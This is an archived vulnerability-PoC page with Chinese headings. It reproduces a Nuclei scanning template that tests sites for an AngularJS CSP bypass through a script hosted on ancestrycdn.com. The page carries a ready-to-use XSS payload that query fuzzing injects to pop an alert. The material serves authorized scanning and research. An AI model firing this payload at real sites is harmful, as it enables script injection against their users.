---
title: 'ancestrycdn-angular-csp-bypass: Content-Security-Policy Bypass - AncestryCDN Angular'
cve: ''
severity: 中危
type: ''
vendor: ''
product: AncestryCDN Angular
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ancestrycdn-angular-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/WPzomXnRsOLk-cM9q5fhLGbb0DANrTHPPkrhWnHTdmZyioctG_bCfKsv3WX66OMuzF5-6yB26dcEa8GsWUjVuW8GhLkuZl5_wJmoGg4_zhelNimsML4XwkHM7dOZJTaD
references:
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques/blob/main/README.md
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://portswigger.net/research/angularjs-csp-bypass-in-56-characters
- https://blog.huli.tw/2022/09/01/en/angularjs-csp-bypass-cdnjs/
- https://security.snyk.io/vuln/SNYK-DOTNET-ANGULARJS-10771086
---

# ancestrycdn-angular-csp-bypass: Content-Security-Policy Bypass - AncestryCDN Angular

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WPzomXnRsOLk-cM9q5fhLGbb0DANrTHPPkrhWnHTdmZyioctG_bCfKsv3WX66OMuzF5-6yB26dcEa8GsWUjVuW8GhLkuZl5_wJmoGg4_zhelNimsML4XwkHM7dOZJTaD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：AncestryCDN Angular
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ancestrycdn-angular-csp-bypass

info:
  name: Content-Security-Policy Bypass - AncestryCDN Angular
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,ancestrycdn-angular,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "ancestry.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: ancestrycdn_angular_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="https://www.ancestrycdn.com/ui-static/lib/angular/1.2.3/angular.min.js"></script><div ng-app ng-csp><div ng-focus="x=$event;" id=f tabindex=0>foo</div><div ng-repeat="(key, value) in x.view"><div ng-if="key == \'window\'">{{ [1].reduce(value.alert, 1); }}</div></div></div></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "ancestrycdn_angular_csp_xss == true"
# digest: 4b0a0048304602210081bc4aa3f69b6c4c2e485894a9f5657e41d8e3bd4e02291078fa81f4ce1933f20221008ae9654e15a4353be049866b870c24a06e3cff062b88a5ee1935e2f4b980eb56:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ancestrycdn-angular-csp-bypass-content-security-policy-bypass-ancestrycdn-angular.yaml`](../../pocs/2025/2025_ancestrycdn-angular-csp-bypass-content-security-policy-bypass-ancestrycdn-angular.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ancestrycdn-angular-csp-bypass.yaml
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques/blob/main/README.md
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://portswigger.net/research/angularjs-csp-bypass-in-56-characters
- https://blog.huli.tw/2022/09/01/en/angularjs-csp-bypass-cdnjs/
- https://security.snyk.io/vuln/SNYK-DOTNET-ANGULARJS-10771086
